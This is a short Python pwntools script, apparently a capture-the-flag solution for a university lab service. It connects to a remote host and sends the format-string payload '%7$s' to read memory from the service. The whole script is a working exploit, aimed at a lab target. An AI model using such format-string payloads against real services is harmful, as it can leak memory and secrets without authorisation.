from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25191

io = remote(HOST, PORT)

payload = b"%7$s"

io.sendline(payload)

response = io.recvall().decode()

print(response)
